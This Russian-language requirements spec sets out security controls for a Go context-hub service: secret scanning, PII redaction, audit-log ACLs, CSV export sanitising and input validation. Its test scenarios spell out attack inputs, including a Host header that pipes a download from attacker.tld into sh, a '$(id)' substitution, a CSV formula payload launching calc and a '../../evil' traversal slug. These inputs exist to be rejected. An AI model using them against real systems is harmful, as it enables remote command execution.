# Capability: security-and-audit

Контур безопасности и аудита обеспечивает fail-closed блокировку секретов, детерминированное маскирование российских персональных данных (PII), строгий запрет на сохранение чувствительных данных в логах и `audit_events`, идемпотентную дедупликацию и ACL журнала аудита в PostgreSQL, защищенный CSV-экспорт и герметичную изоляцию автоматических тестов от хостового окружения разработчика.

## Requirements

### Requirement: Fail-closed сканирование секретов в internal/security и изоляция серверных зависимостей

Единый пакет `internal/security` (`Scanner`, `NewScanner`, `DetectSecrets`, `SanitizeForIngestion`) MUST объединять стандартный набор правил `github.com/zricethezav/gitleaks/v8/detect` с явными детекторами приватных PEM-ключей (`pem-private-key`), Bearer-токенов (`bearer-token`) и явных присваиваний секретов/паролей (`generic-secret-assignment`), возвращая метаданные `SecretFinding` (`RuleID`, `Description`, `Line`) без раскрытия самого секретного значения. Обнаружение секретов MUST работать строго в режиме fail-closed: любое срабатывание блокирует загрузку материалов, спецификаций, предложений, навыков и личных источников в OpenViking/CTX Hub, а также блокирует отправку промптов модели на хуке `BeforeTurn`. Серверные пакеты (`cmd/ctx-serve`, `internal/api`, `internal/jobs`, `internal/mcp`, `internal/sources/*`) MUST использовать `internal/security` и MUST NOT импортировать `internal/harness`.

#### Scenario: Найденный секрет блокирует загрузку в OpenViking и промпт на BeforeTurn без раскрытия значения
- **GIVEN** текст документа или пользовательского промпта, содержащий приватный PEM-ключ или заголовок `Authorization: Bearer <token>`
- **WHEN** вызывается `Scanner.SanitizeForIngestion` перед публикацией в OpenViking/CTX Hub или `Engine.Handle` на событии `BeforeTurn`
- **THEN** загрузка и вызов модели блокируются в режиме fail-closed с указанием `RuleID`, а исходное значение секрета не возвращается и не логируется

#### Scenario: Серверные пакеты изолированы от internal/harness
- **GIVEN** дерево пакетов `internal/api`, `internal/jobs`, `internal/mcp` и `internal/sources/...`
- **WHEN** выполняется проверка зависимостей (`ctx agent arch check` или `go list`)
- **THEN** ни один серверный пакет не импортирует `internal/harness`, используя `internal/security` для сканирования секретов и маскирования PII

### Requirement: Детерминированное маскирование российских персональных данных (PII)

Функция `security.RedactPII` SHALL детерминированно заменять российские персональные идентификаторы и контактные данные на стабильные заглушки до сохранения в общий контекст, публикации в OpenViking или выгрузки в CSV: 20-значные банковские счета (`[REDACTED:ACCOUNT]`), 16-значные номера карт (`[REDACTED:CARD]`), СНИЛС (`[REDACTED:SNILS]`), паспортные реквизиты (`[REDACTED:PASSPORT]`), ОГРН (`[REDACTED:OGRN]`), ИНН (`[REDACTED:INN]`), адреса электронной почты (`[REDACTED:EMAIL]`) и российские номера телефонов (`[REDACTED:PHONE]`). Метод `SanitizeForIngestion` MUST сначала выполнять fail-closed проверку на секреты и возвращать очищенный от PII текст только при нулевом числе найденных секретов.

#### Scenario: Текст с российскими PII заменяется на стабильные заглушки
- **GIVEN** строка с email, российским телефоном `+7 (999) 123-45-67`, СНИЛС, ИНН, номером карты и 20-значным счетом без секретов
- **WHEN** вызывается `Scanner.SanitizeForIngestion`
- **THEN** возвращается пустой список `SecretFinding`, а все персональные данные заменены на `[REDACTED:EMAIL]`, `[REDACTED:PHONE]`, `[REDACTED:SNILS]`, `[REDACTED:INN]`, `[REDACTED:CARD]` и `[REDACTED:ACCOUNT]`

### Requirement: Запрет сырых PII, токенов, PAT и промптов в логах и audit_events с SQL ACL

Обычные логи сервисов, таблица `audit_events`, события SSE, сводки активности и сигналы `WakeSignal` MUST NOT содержать сырые PII, учетные данные, Bearer-токены, API-ключи, Confluence PAT, cookie веб-сессий, содержимое файлов или промпты моделей; допустимы только криптографические хэши (`file_sha256`, `command_sha256`, `payload_hash`), идентификаторы (`actor_id`, `session_id`, `producer_id`, `event_id`), канонические пути и принятые решения. В PostgreSQL столбец `audit_events.audience` MUST быть ограничен условием `CHECK (audience IN ('team', 'restricted'))`, а выборка `ListAuditEvents` при `EnforceACL=true` MUST применять фильтрацию видимости на уровне SQL до оператора `LIMIT` (fail-closed при пустом `ViewerActorID`: видны только `team`; обычный участник видит `team` и собственные `restricted`; `admin` видит все записи).

#### Scenario: SQL ACL до LIMIT не позволяет чужим restricted-событиям вытеснить видимые записи
- **GIVEN** в PostgreSQL записаны 1 собственная `restricted`-запись `dev-1`, 1 общая `team`-запись и 205 чужих `restricted`-записей `dev-2`
- **WHEN** вызывается `ListAuditEvents` с `EnforceACL=true` и `Limit=10` для `dev-1`, для пустого `ViewerActorID` и для `admin`
- **THEN** `dev-1` получает ровно 2 видимые записи, пустой `ViewerActorID` получает только 1 `team`-запись, `admin` получает 10 новейших записей, а недопустимое значение `audience` отклоняется ограничением `CHECK`

#### Scenario: Секреты, токены и тексты сообщений не утекают в audit_events
- **GIVEN** операции создания/отзыва токена, закрытия страницы действий с причиной и публикации сообщений задач
- **WHEN** `ctx-serve` фиксирует соответствующие события в `audit_events`
- **THEN** записи содержат только идентификаторы, пути, решения и метаданные и не содержат сырых токенов, их хэшей-секретов, промптов или текстов сообщений

### Requirement: Дедупликация audit_events по (producer_id, event_id), проверка продюсеров и индексы

Таблица `audit_events` в PostgreSQL MUST поддерживать частичный уникальный индекс `idx_audit_events_producer_event` по `(producer_id, event_id) WHERE producer_id <> '' AND event_id <> ''` для идемпотентной дедупликации, а также индексы `idx_audit_events_session (session_id, occurred_at DESC)` и `idx_audit_events_occurred (occurred_at DESC, id DESC)`. Метод `InsertAuditV1Batch` MUST проверять активность не-viewer актора и привязку `producer_id -> actor_id` в таблице `audit_producers`, вставлять события с `ON CONFLICT DO NOTHING` и при конфликте проверять равенство `payload_hash`, возвращая `ErrAuditCollision` при подмене полезной нагрузки для того же `(producer_id, event_id)`.

#### Scenario: Повторная доставка пакета audit.v1 идемпотентна, а подмена payload_hash отклоняется
- **GIVEN** зарегистрированный активный продюсер в `audit_producers` и пакет событий `audit.v1` с парой `(producer_id, event_id)` и `payload_hash = H1`
- **WHEN** `InsertAuditV1Batch` вызывается повторно с тем же `H1`, а затем с тем же `(producer_id, event_id)`, но измененным `payload_hash = H2`
- **THEN** повтор с `H1` подтверждается без создания дубликата строки в `audit_events`, а запрос с `H2` откатывается с ошибкой `ErrAuditCollision`

### Requirement: Потоковый CSV-экспорт аудита с нейтрализацией OWASP CSV formula injection

Эндпоинт `GET /api/v1/audit/export.csv` (`export-audit-events-csv`) MUST допускать только активного актора с ролью `admin` (`401` без авторизации, `403` для не-администратора), валидировать RFC3339-границы `from` и `to` (`from <= to`), выполнять префетч первого батча (500 строк) до отправки статуса `200 OK` и отдавать данные потоково через курсор `(occurred_at, id)` с заголовками `Content-Type: text/csv; charset=utf-8`, `Content-Disposition: attachment; filename="audit-export.csv"` и `Cache-Control: no-store`. Каждое строковое поле CSV-строки MUST проходить через `security.RedactPII` и `sanitizeCSVCell`, добавляющую префикс `'` к ячейкам, начинающимся с `=`, `+`, `-`, `@`, `\t` или `\r` (включая случаи после ведущих пробелов или управляющих символов), для нейтрализации атак OWASP CSV formula injection.

#### Scenario: CSV-экспорт доступен только admin, маскирует PII и нейтрализует формулы OWASP
- **GIVEN** события аудита, содержащие email и опасные значения вида `=CMD|' /C calc'!A0`, `+1+1` и `  @SUM(A1:A2)`
- **WHEN** к `GET /api/v1/audit/export.csv` обращается обычный участник, а затем администратор
- **THEN** обычный участник получает HTTP `403 Forbidden`, а администратор получает потоковый CSV с `Cache-Control: no-store`, маскированным `[REDACTED:EMAIL]` и префиксом `'` перед всеми формулоподобными ячейками

### Requirement: Герметичная изоляция тестов от хостового ~/.ctx, .worktrees/ и живого control-plane

Наборы тестов, обращающиеся к пользовательскому конфигу, учетным данным, сокетам демона или состоянию worktree (`cmd/ctx/testmain_test.go`, `internal/ctxclient/testmain_test.go` и модульные тесты), MUST изолировать `HOME`, `CTX_HOME` и `XDG_CONFIG_HOME` во временных каталогах (`os.MkdirTemp` / `t.TempDir()`), очищать переменные окружения путей и токенов (`SDD_CONFIG_PATH`, `SDD_CREDENTIALS_PATH`, `SDD_HARNESS_SOCK`, `SDD_HARNESS_STATE_DIR`, `SDD_SOURCES_STATE_DIR`, `OWA_COOKIES_PATH`, `SDD_AUTH_TOKEN`, `SDD_TOKEN`, `SDD_API_KEY`, `SDD_ACTOR_ID`) и фиксировать `CONTROL_PLANE_URL` и `SDD_CONTROL_PLANE_URL` на недоступный локальный адрес (`http://127.0.0.1:1`). Тесты MUST NOT читать или изменять хостовый `~/.ctx`, рабочие каталоги `.worktrees/` или локальный `control-plane` разработчика (`127.0.0.1:8799`), а интеграционные тесты PostgreSQL 17 SHALL выполняться исключительно против одноразовой БД (`SDD_TEST_POSTGRES_DSN` или временный контейнер `postgres:17` с обязательным удалением).

#### Scenario: TestMain в cmd/ctx и internal/ctxclient предотвращает обращения к хостовой среде
- **GIVEN** запущенный на хосте разработчика `control-plane` на `http://127.0.0.1:8799` и заполненный `~/.ctx/`
- **WHEN** запускается `go test ./cmd/ctx/... ./internal/ctxclient/...`
- **THEN** `HOME` и `CTX_HOME` указывают на временный каталог с последующей очисткой, `CONTROL_PLANE_URL` и `SDD_CONTROL_PLANE_URL` равны `http://127.0.0.1:1`, и прогон тестов не изменяет `~/.ctx/` и не создает записей в живом `control-plane`

### Requirement: Санитизация секретов и URL userinfo в ответах `/api/v1/sources`

Эндпоинты `GET /api/v1/sources` и `POST /api/v1/sources` (`internal/api/routes_sources.go`) MUST рекурсивно санитизировать карту `Source.Config` перед сериализацией HTTP-ответа, не изменяя сохраненную в хранилище конфигурацию источника:
- Любые ключи учетных данных (`pat`, `password`, `passwd`, `token`, `secret`, `api_key`, `apikey`, `private_key`, `authorization`, `cookie`, `credential`, без учета регистра) с непустыми значениями MUST заменяться на `"[REDACTED]"`.
- Любые строковые значения (включая вложенные карты и срезы), представляющие URL с встроенным userinfo (например, `https://<user>:<cred>@<host>/repo.git` или `https://<cred>@<host>/...`), MUST очищаться от userinfo перед возвратом клиенту.

#### Scenario: GET /api/v1/sources маскирует Confluence PAT, пароли и userinfo в URL
- **GIVEN** в хранилище зарегистрирован источник `confluence_dc` с `config.pat`, `config.password`, `config.token`, `config.secret` и URL `https://<user>:<cred>@confluence.example/org/repo.git`
- **WHEN** аутентифицированный клиент вызывает `GET /api/v1/sources`
- **THEN** в ответе все секретные ключи заменены на `"[REDACTED]"`, userinfo удален из URL (`https://confluence.example/org/repo.git`), а несекретные поля (например, `space_key`, `branch`) сохраняются без изменений

#### Scenario: POST /api/v1/sources возвращает санитизированный Config при сохранении реального в store
- **GIVEN** администратор отправляет `POST /api/v1/sources` с `config.pat = "<redacted-credential>"` и `config.url = "https://<user>:<cred>@confluence.example/repo.git"`
- **WHEN** обработчик сохраняет источник и формирует HTTP-ответ `200 OK`
- **THEN** HTTP-ответ не содержит исходное значение `config.pat` и userinfo из URL, при этом в хранилище сохранена исходная конфигурация для фоновых воркеров синхронизации

### Requirement: Защита `GET /install.sh` от Host-header shell injection

Эндпоинт `GET /install.sh` (`cmd/ctx-serve/downloads.go`) MUST валидировать заголовок `req.Host` по строгому allowlist (валидный RFC 3986 hostname, IPv4 или IPv6 в квадратных скобках с опциональным числовым портом `1..65535`) до подстановки `origin` в шаблон shell-скрипта. Любой пустой или содержащий метасимволы оболочки, кавычки, пробелы, `$`, обратные кавычки, `;`, `|`, `&`, `/`, `\`, `@`, `?`, `#` или управляющие символы заголовок `Host` MUST отклоняться со статусом HTTP `400 Bad Request` без генерации скрипта.

#### Scenario: Поддельный Host с shell injection отклоняется с HTTP 400
- **GIVEN** запущенный обработчик дистрибуции `cmd/ctx-serve`
- **WHEN** клиент отправляет `GET /install.sh` с заголовком `Host: evil.local"; curl attacker.tld/pwn | sh; #` или `Host: $(id).local`
- **THEN** сервер отвечает HTTP `400 Bad Request` и не возвращает тело `text/x-shellscript`

#### Scenario: Валидный Host с портом или IPv6 формирует корректный скрипт установки
- **GIVEN** запущенный обработчик дистрибуции `cmd/ctx-serve`
- **WHEN** клиент отправляет `GET /install.sh` с `Host: hub.internal:8080` или `Host: [::1]:8799`
- **THEN** сервер отвечает HTTP `200 OK` и подставляет точный валидированный `ORIGIN` в скрипт

### Requirement: Защита от Actor Spoofing в `POST /api/v1/admissions`

Эндпоинт `POST /api/v1/admissions` (`internal/api/routes_audit.go`) MUST требовать аутентифицированного актора (`401 Unauthorized` при отсутствии) и MUST безусловно перезаписывать `adm.ActorID = actor.ID` из аутентифицированного контекста запроса, полностью игнорируя значение `actor_id`, переданное клиентом в JSON-теле.

#### Scenario: Попытка подмены actor_id в POST /api/v1/admissions перезаписывается серверным актором
- **GIVEN** аутентифицированный участник `dev-1` с ролью `member`
- **WHEN** `dev-1` отправляет `POST /api/v1/admissions` с полем `"actor_id": "admin-1"` в теле запроса
- **THEN** сохраненная запись допуска в хранилище и возвращенный JSON содержат `"actor_id": "dev-1"`

### Requirement: Fail-closed сканирование секретов и валидация URI в `POST /api/v1/repos/register`

Эндпоинт `POST /api/v1/repos/register` (`internal/api/repos_api.go`) MUST сканировать все элементы `RemoteURLs` и полезную нагрузку `ArchitectureJSON` через `deps.Scanner` в режиме fail-closed (`503 Service Unavailable` при `deps.Scanner == nil`, `422 Unprocessable Entity` при обнаружении секретов или встроенных учетных данных в URL) до сохранения записи репозитория. При синхронизации спецификаций `in.Body.Specs` обработчик MUST валидировать каждый сформированный `VikingURI` через `openviking.ValidateResourceURI` и возвращать `422 Unprocessable Entity` при невалидном или traversal-URI до вызова `UpsertMaterial`.

#### Scenario: Секрет в RemoteURLs или ArchitectureJSON блокирует регистрацию репозитория
- **GIVEN** аутентифицированный участник и активный `deps.Scanner`
- **WHEN** отправляется `POST /api/v1/repos/register` с токеном в `remote_urls` или в `architecture_json`
- **THEN** сервер отклоняет запрос с HTTP `422 Unprocessable Entity` и не сохраняет запись репозитория в хранилище

#### Scenario: Невалидный или traversal-URI спецификации отклоняется через ValidateResourceURI
- **GIVEN** аутентифицированный участник и активный `deps.Scanner`
- **WHEN** отправляется `POST /api/v1/repos/register` с `slug = "../../evil"` или `repo_id`, формирующим недопустимый `viking://` URI
- **THEN** проверка `openviking.ValidateResourceURI` отклоняет запрос с HTTP `422 Unprocessable Entity` до вызова `UpsertMaterial`
